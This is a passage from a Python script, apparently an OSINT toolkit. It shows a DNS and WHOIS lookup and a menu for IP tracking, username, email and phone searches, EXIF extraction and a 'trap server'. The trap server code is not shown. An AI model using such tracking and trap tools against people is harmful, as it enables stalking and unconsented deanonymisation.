    try:
        for qtype in ['A', 'MX', 'NS']:
            try:
                answers = dns.resolver.resolve(domain, qtype)
                print(f"  {Fore.CYAN}[{qtype}] {Style.RESET_ALL}", end="")
                for rdata in answers: print(rdata.to_text(), end=" | ")
                print()
            except: print(f"  {Fore.CYAN}[{qtype}] {Style.RESET_ALL}Not found")
    except Exception as e: print(Fore.RED + f"[!] DNS Error: {e}")
    
    print(Fore.YELLOW + f"\n[*] WHOIS Data:")
    try:
        w = whois.whois(domain)
        print(f"  Registrar: {w.registrar}\n  Creation: {w.creation_date}")
    except Exception as e: print(Fore.RED + f"[!] WHOIS Error: {e}")

# ==========================================
# 🎯 MAIN MENU
# ==========================================
def main():
    check_for_updates()
    show_intro()
    
    while True:
        print("\n" + "="*55)
        print(f"{Fore.CYAN}1.{Fore.WHITE} 🎯 Advanced IP Tracker")
        print(f"{Fore.CYAN}2.{Fore.WHITE} 🕵️ CyberFind (OSINT Search)")
        print(f"{Fore.CYAN}3.{Fore.WHITE} 🌐 DNS & WHOIS Lookup")
        print(f"{Fore.CYAN}4.{Fore.WHITE} 📸 EXIF Metadata Extractor")
        print(f"{Fore.CYAN}5.{Fore.WHITE} 🖼️ ELA (Image Manipulation Check)")
        print(f"{Fore.RED}6.{Fore.WHITE} 📹 Customizable Trap Server (Main)")
        print(f"{Fore.RED}0.{Fore.WHITE} ❌ EXIT TOOL")
        print("="*55)
        
        choice = console.input("\n[bold yellow]root@tuhin118:~# [/]")
        
        if choice == '1':
            advanced_ip_tracker()
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '2':
            print("\n[+] CyberFind Menu:")
            print(" 1. Username Search (200+ sites)")
            print(" 2. Email Search")
            print(" 3. Phone Number Search")
            sub = console.input("[cyan]Select option > [/]")
            if sub == '1': cyberfind_username()
            elif sub == '2': cyberfind_email()
            elif sub == '3': cyberfind_phone()
            else: print(Fore.RED + "[!] Invalid option.")
            
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '3':
            dns_whois_lookup()
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '4':
            exif_extractor()
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '5':
            ela_analysis()
            input(Fore.YELLOW + "\nPress Enter to return to Main Menu...")
            clear_screen()
        elif choice == '6':
            trap = TrapManager(port=8081) 
            try:
                trap.run()
                input(Fore.YELLOW + "\nPress Enter to stop server...")
            except KeyboardInterrupt: print(Fore.RED + "\n[!] Server stopped.")
            clear_screen()
        elif choice == '0':
            print(Fore.RED + Style.BRIGHT + "\n[*] Shutting down TRACKER & OSINT TOOLKIT...")
            sys.exit()
        else:
            print(Fore.RED + "[!] Invalid choice. Try again.")

if __name__ == "__main__":
    try: main()
    except KeyboardInterrupt: sys.exit()
